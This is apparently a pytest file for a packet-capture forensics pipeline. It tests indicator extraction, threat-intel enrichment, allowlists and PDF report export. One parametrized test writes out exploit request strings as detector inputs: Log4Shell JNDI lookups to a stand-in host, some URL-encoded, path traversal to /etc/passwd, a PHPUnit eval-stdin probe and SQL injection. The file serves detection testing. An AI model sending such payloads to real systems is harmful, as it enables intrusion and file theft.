"""Tests for IOC enrichment skip path, rollback wipe, hash dedup, and PDF export."""

from datetime import datetime, timezone
from uuid import uuid4

import httpx
import pytest
import respx
from sqlalchemy import func, select

from core.config import settings
from core.database import get_sync_session
from models.investigation import AgentInvestigation
from models.investigation_evidence import InvestigationEvidence
from models.node import MonitoredNode
from models.pcap_analysis import (
    PcapAnalysisRuns,
    PcapArtifacts,
    PcapCveMatches,
    PcapFlows,
    PcapIocs,
    PcapThreatIntelCache,
)
from services.pcap_report_pdf import build_investigation_pdf
from workers.pcap import detections
from workers.pcap_pipeline import (
    handle_chain_failure,
    pcap_analysis_match_cve,
    pcap_analysis_enrich_iocs,
    pcap_analysis_extract_iocs,
    start_pcap_analysis,
)


def _seed_evidence(tmp_path, monkeypatch, *, sha256: str | None = None, status: str = "complete"):
    monkeypatch.setattr(settings, "PCAP_STORAGE_DIR", tmp_path)
    pcap = tmp_path / "seed.pcap"
    # Minimal classic PCAP global header only is enough for storage presence checks
    pcap.write_bytes(b"\xd4\xc3\xb2\xa1" + b"\x00" * 20)

    with get_sync_session() as session:
        node = MonitoredNode(hostname=f"node-{uuid4().hex[:8]}", collector_url="http://127.0.0.1:20000", active=True)
        session.add(node)
        session.flush()
        inv = AgentInvestigation(node_id=node.id, trigger_type="manual", status="complete")
        session.add(inv)
        session.flush()
        ev = InvestigationEvidence(
            investigation_id=inv.id,
            node_id=node.id,
            evidence_type="pcap_collection",
            file_name="seed.pcap",
            storage_key="seed.pcap",
            status=status,
            sha256=sha256,
            collector_sha256=sha256,
        )
        session.add(ev)
        session.commit()
        return ev.id, inv.id, node.id


def test_enrich_iocs_skips_without_api_keys(tmp_path, monkeypatch):
    monkeypatch.setattr(settings, "ABUSEIPDB_API_KEY", "")
    monkeypatch.setattr(settings, "OTX_API_KEY", "")
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch)
    run_id = uuid4().hex
    with get_sync_session() as session:
        session.add(
            PcapAnalysisRuns(
                run_id=run_id,
                evidence_id=ev_id,
                investigation_id=inv_id,
                node_id=node_id,
                status="running",
                current_step="extract_iocs",
            )
        )
        session.commit()

    result = pcap_analysis_enrich_iocs({"evidence_id": ev_id, "run_id": run_id})
    assert result["status"] == "complete"
    assert result["enriched"] == 0
    assert result["skipped"] == "no_api_keys"


def test_handle_chain_failure_deletes_partial_child_rows(tmp_path, monkeypatch):
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch)
    run_id = uuid4().hex
    with get_sync_session() as session:
        session.add(
            PcapAnalysisRuns(
                run_id=run_id,
                evidence_id=ev_id,
                investigation_id=inv_id,
                node_id=node_id,
                status="running",
                current_step="extract_flows",
            )
        )
        session.flush()
        session.add(
            PcapFlows(
                run_id=run_id,
                evidence_id=ev_id,
                src_ip="10.0.0.1",
                dst_ip="10.0.0.2",
                src_port=1234,
                dst_port=80,
                protocol="tcp",
                flow_key="10.0.0.1:1234-10.0.0.2:80-tcp",
                packet_count=2,
                byte_count=100,
                first_seen=datetime.now(timezone.utc),
                last_seen=datetime.now(timezone.utc),
            )
        )
        session.add(
            PcapIocs(
                run_id=run_id,
                evidence_id=ev_id,
                ioc_type="ipv4",
                ioc_value="203.0.113.9",
                context={},
                is_allowlisted=False,
            )
        )
        session.commit()

    handle_chain_failure(None, Exception("boom"), run_id=run_id, evidence_id=ev_id)

    with get_sync_session() as session:
        run = session.execute(select(PcapAnalysisRuns).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()
        assert run.status == "rolled_back"
        flows = session.execute(select(func.count(PcapFlows.id)).where(PcapFlows.run_id == run_id)).scalar_one()
        iocs = session.execute(select(func.count(PcapIocs.id)).where(PcapIocs.run_id == run_id)).scalar_one()
        assert flows == 0
        assert iocs == 0
        # Original evidence row remains
        ev = session.execute(select(InvestigationEvidence).where(InvestigationEvidence.id == ev_id)).scalar_one()
        assert ev.storage_key == "seed.pcap"


def test_start_pcap_analysis_reuses_complete_run_by_sha256(tmp_path, monkeypatch):
    fingerprint = "a" * 64
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch, sha256=fingerprint)
    prior_run = uuid4().hex
    with get_sync_session() as session:
        session.add(
            PcapAnalysisRuns(
                run_id=prior_run,
                evidence_id=ev_id,
                investigation_id=inv_id,
                node_id=node_id,
                status="complete",
                current_step="score_severity",
                completed_at=datetime.now(timezone.utc),
            )
        )
        session.commit()

    result = start_pcap_analysis(ev_id)
    assert result["reused"] is True
    assert result["run_id"] == prior_run
    assert result["status"] == "complete"


def test_build_investigation_pdf_returns_pdf_bytes():
    pdf = build_investigation_pdf(
        {
            "exported_at": "2026-11-18T00:00:00+00:00",
            "investigation": {"id": 7, "status": "complete", "trigger_type": "manual", "node": {"hostname": "web-01"}},
            "evidence_count": 1,
            "flows_count": 3,
            "iocs_count": 2,
            "cves_count": 1,
            "severity": {"overall_score": 8.1, "overall_severity": "high", "top_risk_factors": []},
            "iocs": [{"type": "ipv4", "value": "203.0.113.10", "allowlisted": False}],
            "cve_matches": [{"cve_id": "CVE-2021-44228", "cvss": 10.0, "severity": "critical"}],
            "artifacts": [{"type": "http_response", "sha256": "b" * 64}],
        }
    )
    assert pdf.startswith(b"%PDF-1.4")
    assert b"%%EOF" in pdf
    assert len(pdf) > 200


def _run_with_iocs(tmp_path, monkeypatch, values, ioc_type="sha256"):
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch)
    run_id = uuid4().hex
    with get_sync_session() as session:
        session.add(PcapAnalysisRuns(run_id=run_id, evidence_id=ev_id, investigation_id=inv_id, node_id=node_id,
                                     status="running", current_step="extract_iocs"))
        session.flush()
        session.add_all(PcapIocs(run_id=run_id, evidence_id=ev_id, ioc_type=ioc_type, ioc_value=v,
                                 context={}, is_allowlisted=False) for v in values)
        session.commit()
    return run_id


def _otx_only(monkeypatch):
    monkeypatch.setattr(settings, "ABUSEIPDB_API_KEY", "")
    monkeypatch.setattr(settings, "OTX_API_KEY", "k" * 40)
    monkeypatch.setattr(settings, "PCAP_THREAT_FEEDS_ENABLED", False)


def _hashes(n):
    return [uuid4().hex * 2 for _ in range(n)]


@pytest.mark.parametrize("address", ["100.64.0.1", "198.51.100.7", "::ffff:10.0.0.1"])
def test_carrier_grade_nat_and_documentation_ranges_are_not_sent_to_intel_services(address):
    assert detections.is_ioc_allowlisted("ipv6" if ":" in address else "ipv4", address, [])[0] is True


def test_domain_allowlist_wildcard_does_not_match_lookalike_suffix():
    rules = [("domain", "*.example.com", "")]
    assert detections.is_ioc_allowlisted("domain", "a.example.com", rules)[0] is True
    assert detections.is_ioc_allowlisted("domain", "evil-example.com", rules)[0] is False


def test_otx_lookup_keeps_a_hostile_domain_inside_its_path_segment():
    with respx.mock as mock:
        route = mock.get(url__startswith="https://otx.alienvault.com/").respond(200, json={})
        detections._lookup_otx("a/../../pulses/x?y=1#z", "k")
    request = route.calls[0].request
    assert request.url.raw_path.count(b"/") == 6 and b"?" not in request.url.raw_path


def test_enrichment_stops_calling_out_before_the_task_time_limit(tmp_path, monkeypatch):
    _otx_only(monkeypatch)
    monkeypatch.setattr(settings, "PCAP_TASK_SOFT_TIME_LIMIT", 60)
    clock = [1000.0]
    monkeypatch.setattr(detections, "time", type("T", (), {
        "monotonic": staticmethod(lambda: clock[0]),
        "sleep": staticmethod(lambda s: clock.__setitem__(0, clock[0] + s))}))
    calls = []
    monkeypatch.setattr(detections, "_lookup_otx", lambda *a: calls.append(a) or {"provider": "otx", "score": 0})
    run_id = _run_with_iocs(tmp_path, monkeypatch, _hashes(30))
    result = pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    assert result["status"] == "complete" and 0 < len(calls) < 30
    assert clock[0] - 1000.0 < 60


def test_enrichment_commits_its_cache_so_other_runs_are_not_blocked(tmp_path, monkeypatch):
    _otx_only(monkeypatch)
    hashes = _hashes(3)
    monkeypatch.setattr(detections.time, "sleep", lambda s: None)
    visible = []

    def lookup(value, key):
        with get_sync_session() as other:
            visible.append(other.query(PcapThreatIntelCache).filter(PcapThreatIntelCache.ioc_value.in_(hashes)).count())
        return {"provider": "otx", "score": 6, "description": "OTX pulses 6"}

    monkeypatch.setattr(detections, "_lookup_otx", lookup)
    run_id = _run_with_iocs(tmp_path, monkeypatch, hashes)
    pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    assert visible == [0, 1, 2]


def test_rerunning_enrichment_does_not_duplicate_provider_hits(tmp_path, monkeypatch):
    _otx_only(monkeypatch)
    monkeypatch.setattr(detections, "_lookup_otx",
                        lambda *a: {"provider": "otx", "score": 7, "description": "OTX pulses 7"})
    digest = _hashes(1)[0]
    run_id = _run_with_iocs(tmp_path, monkeypatch, [digest])
    for _ in range(2):
        pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        match = session.execute(select(PcapIocs.threat_intel_match).where(PcapIocs.run_id == run_id)).scalar_one()
    assert [m["provider"] for m in match["providers"]] == ["otx"]


def test_dns_answer_that_is_not_an_address_is_not_an_ioc(tmp_path, monkeypatch):
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch)
    run_id = uuid4().hex
    with get_sync_session() as session:
        session.add(PcapAnalysisRuns(run_id=run_id, evidence_id=ev_id, investigation_id=inv_id, node_id=node_id,
                                     status="running", current_step="parse_capture"))
        session.flush()
        session.add(PcapArtifacts(run_id=run_id, evidence_id=ev_id, artifact_type="dns_response", metadata_json={
            "query_name": "Evil.Example.COM.",
            "answers": [{"type": 1, "rdata": "../../x"}, {"type": 1, "rdata": "93.184.216.34"}]}))
        session.add(PcapArtifacts(run_id=run_id, evidence_id=ev_id, artifact_type="tls_client_hello",
                                  metadata_json={"sni": "evil.example.com"}))
        session.commit()
    pcap_analysis_extract_iocs({"evidence_id": ev_id, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        rows = {(r.ioc_type, r.ioc_value) for r in session.execute(select(PcapIocs).where(PcapIocs.run_id == run_id)).scalars()}
    assert rows == {("domain", "evil.example.com"), ("ipv4", "93.184.216.34")}


def test_only_the_service_port_of_a_connection_is_watch_listed(tmp_path, monkeypatch):
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch)
    run_id = uuid4().hex
    now = datetime.now(timezone.utc)
    with get_sync_session() as session:
        session.add(PcapAnalysisRuns(run_id=run_id, evidence_id=ev_id, investigation_id=inv_id, node_id=node_id,
                                     status="running", current_step="parse_capture"))
        session.flush()
        for sport, dport in ((4444, 443), (51000, 1337)):  # a client that happened to pick 4444; a service on 1337
            session.add(PcapFlows(run_id=run_id, evidence_id=ev_id, src_ip="10.0.0.5", dst_ip="93.184.216.34",
                                  src_port=sport, dst_port=dport, protocol="tcp",
                                  flow_key=f"tcp:10.0.0.5:{sport}-93.184.216.34:{dport}", packet_count=1,
                                  byte_count=60, first_seen=now, last_seen=now))
        session.commit()
    pcap_analysis_extract_iocs({"evidence_id": ev_id, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        ports = set(session.execute(select(PcapIocs.ioc_value).where(
            PcapIocs.run_id == run_id, PcapIocs.ioc_type == "port")).scalars())
    assert ports == {"1337"}


def test_allowlist_entries_for_hashes_ja3_and_urls_are_honoured_case_insensitively():
    rules = [("sha256", "a" * 64, "known good"), ("ja3", "b" * 32, "our agent"), ("url", "http://x/y", "health check")]
    assert detections.is_ioc_allowlisted("sha256", "A" * 64, rules) == (True, "known good")
    assert detections.is_ioc_allowlisted("ja3", "b" * 32, rules) == (True, "our agent")
    assert detections.is_ioc_allowlisted("url", "http://x/y", rules) == (True, "health check")
    assert detections.is_ioc_allowlisted("sha256", "c" * 64, rules)[0] is False
    assert detections.is_ioc_allowlisted("ja3", "a" * 32, rules)[0] is False  # same value, other type


def _seed_run(tmp_path, monkeypatch, artifacts):
    ev_id, inv_id, node_id = _seed_evidence(tmp_path, monkeypatch)
    run_id = uuid4().hex
    with get_sync_session() as session:
        session.add(PcapAnalysisRuns(run_id=run_id, evidence_id=ev_id, investigation_id=inv_id, node_id=node_id,
                                     status="running", current_step="parse_capture"))
        session.flush()
        session.add_all(PcapArtifacts(run_id=run_id, evidence_id=ev_id, **a) for a in artifacts)
        session.commit()
    return ev_id, run_id


@pytest.mark.parametrize("uri, expected", [
    ("/?q=${jndi:ldap://evil.example/a}", {"CVE-2021-44228"}),
    ("/?q=%24%7Bjndi%3Aldap%3A%2F%2Fevil.example%2Fa%7D", {"CVE-2021-44228"}),
    ("/?q=%2524%257Bjndi%253Aldap%253A%252F%252Fevil.example%252Fa%257D", {"CVE-2021-44228"}),
    ("/cgi-bin/.%2e/.%2e/etc/passwd", {"CVE-2021-41773", "WEB-TRAVERSAL"}),
    ("/search?q=jndi+is+a+java+api&x=%E2%9C%93", set()),
    ("/vendor/phpunit/phpunit/src/Util/PHP/eval-stdin.php", {"CVE-2017-9841"}),
    ("/vendor/phpunit/readme.md", set()),
    ("/item?id=1%20UNION%20SELECT%20username,password%20FROM%20users", {"WEB-SQLI"}),
    ("/item?id=1+union+all+select+null,null--", {"WEB-SQLI"}),
    ("/item?id=1%27%20OR%20%271%27%3D%271", {"WEB-SQLI"}),
    ("/blog?q=how+a+union+of+two+sets+is+select+ed", set()),
    ("/download?f=../../../../etc/passwd", {"WEB-TRAVERSAL"}),
    ("/download?f=..%2f..%2f..%2fwindows/win.ini", {"WEB-TRAVERSAL"}),
    ("/docs/../images/logo.png", set()),
])
def test_exploit_signatures_are_found_in_url_encoded_requests_too(tmp_path, monkeypatch, uri, expected):
    ev_id, run_id = _seed_run(tmp_path, monkeypatch, [
        {"artifact_type": "http_request", "metadata_json": {"uri": uri, "headers": {"host": "victim.example"}}}])
    pcap_analysis_match_cve({"evidence_id": ev_id, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        found = set(session.execute(select(PcapCveMatches.cve_id).where(PcapCveMatches.run_id == run_id)).scalars())
    assert found == expected


def test_no_signature_can_be_made_slow_by_a_hostile_request():
    import time

    hostile = ["../" * 30_000, "union " + "/*" * 20_000, "'" + " " * 50_000 + "or", "${" * 30_000, "/phpunit/" + "a/" * 50_000, "a" * 200_000]
    for signature in detections.CVE_SIGNATURES:
        for text in hostile:
            started = time.perf_counter()
            signature["pattern"].search(text)
            assert time.perf_counter() - started < 0.5, (signature["cve_id"], text[:12])


@pytest.mark.parametrize("name, listed", [
    ("printer.local", True), ("wpad", True), ("nas.corp.internal", True), ("fileserver.lan", True), ("localhost", True),
    ("7.1.168.192.in-addr.arpa", True), ("router.home.arpa", True), ("PC-01.localdomain.", True),
    ("evil.example.com", False), ("a.b.co.uk", False), ("xn--80ak6aa92e.com", False), ("corp.com", False),
    ("lanparty.net", False), ("local.example.org", False),
])
def test_internal_host_names_are_never_candidates_for_outside_lookups(name, listed):
    assert detections.is_ioc_allowlisted("domain", name, [])[0] is listed


def test_ipv6_dns_answers_become_indicators_and_garbage_does_not(tmp_path, monkeypatch):
    ev_id, run_id = _seed_run(tmp_path, monkeypatch, [{"artifact_type": "dns_response", "metadata_json": {
        "query_name": "v6.example.net",
        "answers": [{"type": 28, "rdata": "2606:4700::6810:84e5"}, {"type": 28, "rdata": "abcd"}, {"type": 5, "rdata": "x.example.net"}]}}])
    pcap_analysis_extract_iocs({"evidence_id": ev_id, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        rows = {(r.ioc_type, r.ioc_value) for r in session.execute(select(PcapIocs).where(PcapIocs.run_id == run_id)).scalars()}
    assert rows == {("domain", "v6.example.net"), ("ipv6", "2606:4700::6810:84e5")}


def _sources(run_id):
    with get_sync_session() as session:
        return session.execute(select(PcapAnalysisRuns.engine_versions).where(PcapAnalysisRuns.run_id == run_id)).scalar_one()["intel_sources"]


@pytest.mark.parametrize("status", [401, 403, 429])
def test_a_service_that_refuses_us_is_asked_once_and_not_claimed_as_checked(tmp_path, monkeypatch, status):
    _otx_only(monkeypatch)
    monkeypatch.setattr(detections.time, "sleep", lambda s: None)
    run_id = _run_with_iocs(tmp_path, monkeypatch, _hashes(5))
    with respx.mock as mock:
        route = mock.get(url__startswith="https://otx.alienvault.com/").respond(status)
        result = pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    assert len(route.calls) == 1 and result["status"] == "complete" and list(result["refused"]) == ["otx"]
    assert [s["name"] for s in _sources(run_id)] == []


def test_a_clean_answer_replaces_an_earlier_hit_from_the_same_service(tmp_path, monkeypatch):
    _otx_only(monkeypatch)
    digest = _hashes(1)[0]
    run_id = _run_with_iocs(tmp_path, monkeypatch, [digest])
    for score in (9, 0):
        with get_sync_session() as session:
            session.query(PcapThreatIntelCache).filter(PcapThreatIntelCache.ioc_value == digest).delete()
            session.commit()
        monkeypatch.setattr(detections, "_lookup_otx",
                            lambda *a, score=score: {"provider": "otx", "score": score, "description": f"OTX pulses {score}"})
        pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        assert session.execute(select(PcapIocs.threat_intel_match).where(PcapIocs.run_id == run_id)).scalar_one() is None


def test_when_time_runs_out_the_busiest_indicators_are_checked_first_and_the_rest_are_reported(tmp_path, monkeypatch):
    _otx_only(monkeypatch)
    monkeypatch.setattr(settings, "PCAP_TASK_SOFT_TIME_LIMIT", 60)
    clock = [1000.0]
    monkeypatch.setattr(detections, "time", type("T", (), {
        "monotonic": staticmethod(lambda: clock[0]),
        "sleep": staticmethod(lambda s: clock.__setitem__(0, clock[0] + s))}))
    asked = []
    monkeypatch.setattr(detections, "_lookup_otx", lambda v, k: asked.append(v) or {"provider": "otx", "score": 0})
    hashes = _hashes(20)
    run_id = _run_with_iocs(tmp_path, monkeypatch, hashes)
    busy = set(hashes[12:])  # stored last, so only an explicit ordering puts them first
    with get_sync_session() as session:
        for ioc in session.execute(select(PcapIocs).where(PcapIocs.run_id == run_id, PcapIocs.ioc_value.in_(busy))).scalars():
            ioc.occurrence_count = 50
        session.commit()
    pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    assert set(asked[:len(busy)]) == busy
    (source,) = _sources(run_id)
    assert source["name"] == "AlienVault OTX" and source["unchecked"] == 20 - len(asked)


def test_the_body_of_a_web_page_is_not_looked_up_as_a_file_hash(tmp_path, monkeypatch):
    _otx_only(monkeypatch)
    monkeypatch.setattr(detections.time, "sleep", lambda s: None)
    page, program, domain = uuid4().hex * 2, uuid4().hex * 2, f"{uuid4().hex[:12]}.example.net"  # answers are cached 24 h
    ev_id, run_id = _seed_run(tmp_path, monkeypatch, [
        {"artifact_type": "http_response", "sha256": page}, {"artifact_type": "http_file", "sha256": program}])
    with get_sync_session() as session:
        ids = dict(session.execute(select(PcapArtifacts.sha256, PcapArtifacts.id).where(PcapArtifacts.run_id == run_id)).all())
        session.add_all(PcapIocs(run_id=run_id, evidence_id=ev_id, ioc_type=t, ioc_value=v, artifact_id=a, context={}, is_allowlisted=False)
                        for t, v, a in (("sha256", page, ids[page]), ("sha256", program, ids[program]), ("domain", domain, None)))
        session.commit()
    asked = []
    monkeypatch.setattr(detections, "_lookup_otx", lambda v, k: asked.append(v) or {"provider": "otx", "score": 0})
    pcap_analysis_enrich_iocs({"evidence_id": ev_id, "run_id": run_id}, run_id=run_id)
    assert asked == [program]


def _big_payload():
    evil = "</para><b>x\x00\x07 <font color=red> Привет ‮"  # markup, control characters, text the font cannot draw
    return {
        "exported_at": "2026-12-04T10:00:00+00:00",
        "investigation": {"id": 9, "status": "complete", "trigger_type": "alert", "node": {"id": 1, "hostname": evil}},
        "evidence_count": 80, "flows_count": 5, "iocs_count": 600, "cves_count": 2,
        "severity": {"overall_score": 7.0, "overall_severity": "high", "evidence_id": 3,
                     "top_risk_factors": [{"severity": "high", "title": evil, "points": 70}]},
        "evidence": [{"id": n, "file_name": f"capture_{n}.pcap.zst", "status": "complete", "size_bytes": 10, "packet_count": 4,
                      "sha256": f"{n:064x}", "collector_sha256": f"{n:064x}" if n % 2 else "0" * 64,
                      "capture_started_at": "2026-12-04T10:00:00+00:00", "capture_finished_at": "bad date"} for n in range(80)],
        "detections": [{"severity": "high", "description": evil, "confidence": "high", "mitre_technique": "T1190"}] * 3,
        "iocs": [{"type": "domain", "value": f"h{n % 40}.{evil}.example.com", "allowlisted": False, "threat_intel_match": None}
                 for n in range(600)],
        "cve_matches": [{"cve_id": "CVE-2021-44228", "cvss": 10.0, "severity": "critical", "location": evil}] * 5,
        "artifacts": [{"type": "http_file", "sha256": f"{n:064x}", "size_bytes": n} for n in range(80)],
        "analysis": {"engine": evil, "limits": [evil], "intel_sources": ["Spamhaus DROP"]},
    }


def test_the_report_is_a_multi_page_a4_pdf_that_survives_huge_and_hostile_input():
    import re

    pdf = build_investigation_pdf(_big_payload())
    assert pdf.startswith(b"%PDF-") and pdf.rstrip().endswith(b"%%EOF")
    assert len(re.findall(rb"/Type /Page\b", pdf)) >= 3 and b"/MediaBox [ 0 0 595.2756 841.8898 ]" in pdf
    assert b"/FontFile2" in pdf  # fonts are embedded
    assert b"PALANTIR-INV-9" in pdf  # document title metadata
    assert len(pdf) < 2_000_000  # row caps keep a 600-indicator investigation small


def test_the_report_repeats_nothing_and_states_missing_data_plainly():
    from services.pcap_report_pdf import _limitations, _once

    rows = [{"type": "ipv4", "value": "198.51.100.1"}] * 50 + [{"type": "ipv4", "value": "198.51.100.2"}]
    assert len(_once(rows, lambda r: (r["type"], r["value"]))) == 2
    assert any("No analysis run completed" in line for line in _limitations({}))
    assert any("3 packet" in line for line in _limitations({"severity": {}, "evidence": [{"dropped_packets": 3, "status": "complete"}]}))
    assert build_investigation_pdf({}).startswith(b"%PDF-")  # an empty export still produces a report


@pytest.mark.asyncio
async def test_the_pdf_export_carries_a_checksum_the_receiver_can_verify(tmp_path, monkeypatch):
    import hashlib

    from core.api_auth import get_api_role
    from httpx import ASGITransport, AsyncClient
    from main import app

    _ev, inv_id, _node = _seed_evidence(tmp_path, monkeypatch)
    app.dependency_overrides[get_api_role] = lambda: "admin"
    try:
        async with AsyncClient(transport=ASGITransport(app=app), base_url="http://t") as client:
            response = await client.get(f"/api/v1/investigations/{inv_id}/export", params={"format": "pdf"})
    finally:
        app.dependency_overrides.pop(get_api_role, None)
    assert response.status_code == 200 and response.headers["content-type"] == "application/pdf"
    assert response.headers["x-content-sha256"] == hashlib.sha256(response.content).hexdigest()
    assert response.headers["cache-control"] == "no-store"


def test_a_finding_seen_in_every_overlapping_capture_is_listed_once():
    one = _big_payload()
    one["detections"] = [{"severity": "high", "description": "Exploit attempt: CVE-2021-44228", "confidence": "high"}]
    three = {**one, "detections": one["detections"] * 3}
    assert abs(len(build_investigation_pdf(three)) - len(build_investigation_pdf(one))) < 300


def test_community_noise_about_a_popular_service_is_not_a_threat_hit(tmp_path, monkeypatch):
    # Seen live: GitHub's CDN had AbuseIPDB confidence 48 and 50 OTX pulses, and claude.ai 15 pulses.
    monkeypatch.setattr(settings, "ABUSEIPDB_API_KEY", "k" * 80)
    monkeypatch.setattr(settings, "OTX_API_KEY", "k" * 40)
    monkeypatch.setattr(settings, "PCAP_THREAT_FEEDS_ENABLED", False)
    monkeypatch.setattr(detections.time, "sleep", lambda s: None)
    ip, domain = f"45.{uuid4().int % 256}.{uuid4().int % 256}.9", f"{uuid4().hex[:12]}.example.net"
    run_id = _run_with_iocs(tmp_path, monkeypatch, [ip], "ipv4")
    with get_sync_session() as session:
        first = session.execute(select(PcapIocs).where(PcapIocs.run_id == run_id)).scalar_one()
        session.add(PcapIocs(run_id=run_id, evidence_id=first.evidence_id, ioc_type="domain", ioc_value=domain,
                             context={}, is_allowlisted=False))
        session.commit()
    with respx.mock(assert_all_called=False) as mock:
        otx = mock.get(url__startswith="https://otx.alienvault.com/").respond(200, json={"pulse_info": {"count": 50}})
        mock.get(url__startswith="https://api.abuseipdb.com/").respond(200, json={"data": {"abuseConfidenceScore": 48}})
        pcap_analysis_enrich_iocs({"evidence_id": 1, "run_id": run_id}, run_id=run_id)
    with get_sync_session() as session:
        matches = session.execute(select(PcapIocs.threat_intel_match).where(PcapIocs.run_id == run_id)).scalars().all()
    assert matches == [None, None] and not otx.calls
    assert {s["name"]: s["covers"] for s in _sources(run_id)} == {"AbuseIPDB": "IP addresses", "AlienVault OTX": "files"}


@pytest.mark.parametrize("match, adverse", [
    ({"provider": "otx", "score": 3}, False), ({"provider": "otx", "score": 5}, True), ({"provider": "otx", "score": 0}, False),
    ({"provider": "abuseipdb", "score": 74}, False), ({"provider": "abuseipdb", "score": 75}, True),
    ({"provider": "Built-in signatures", "score": 1}, True), ({"provider": "x", "score": None}, False)])
def test_a_trace_of_community_reports_is_not_a_threat_hit(match, adverse):
    assert detections._is_adverse(match) is adverse


def test_overlapping_capture_windows_are_stated_in_the_report():
    from services.pcap_report_pdf import _limitations

    early = {"id": 1, "capture_started_at": "2026-12-04T13:19:00+00:00", "capture_finished_at": "2026-12-04T13:24:53+00:00"}
    late = {"id": 2, "capture_started_at": "2026-12-04T13:23:25+00:00", "capture_finished_at": "2026-12-04T13:27:44+00:00"}
    assert any("evidence 1 and 2 overlap" in line for line in _limitations({"severity": {}, "evidence": [late, early]}))
    assert not any("overlap" in line for line in _limitations({"severity": {}, "evidence": [early]}))


def test_every_technique_a_detector_emits_has_a_name_and_an_action_in_the_report():
    import re
    from pathlib import Path

    from services.attack_reference import ATTACK

    sources = (Path(__file__).resolve().parents[1] / "workers").rglob("*.py")
    used = {code for f in sources for code in re.findall(r'mitre_technique="(T[0-9.]+)"', f.read_text())}
    assert used and used <= set(ATTACK)


def test_a_technique_seen_only_in_late_findings_still_gets_an_action():
    from services.pcap_report_pdf import _findings, _techniques

    early = [{"severity": "high", "description": f"attack {n}", "mitre_technique": "T1190"} for n in range(80)]
    late = [{"severity": "low", "description": "a scan", "mitre_technique": "T1046"}]
    assert [code for code, _worst, _refs in _techniques(_findings({"detections": early + late}))] == ["T1190", "T1046"]
